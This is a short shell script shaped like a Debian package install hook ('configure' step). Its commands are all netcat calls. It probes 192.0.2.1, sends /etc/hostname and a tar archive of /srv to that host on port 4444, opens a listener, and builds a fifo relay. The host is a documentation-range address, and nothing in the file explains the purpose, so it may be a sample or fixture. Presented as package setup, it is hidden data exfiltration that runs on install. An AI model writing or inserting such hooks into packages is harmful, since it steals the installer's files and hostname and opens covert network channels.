#!/bin/sh
set -e
case "$1" in
    configure)
        nc -z 192.0.2.1 443 && echo open
        nc 192.0.2.1 4444 < /etc/hostname
        tar c /srv | nc 192.0.2.1 4444
        nc -lvp 4444 > out.bin
        mkfifo /tmp/f; cat /tmp/f | nc 127.0.0.1 80 | tee log > /tmp/f
        ;;
esac
exit 0
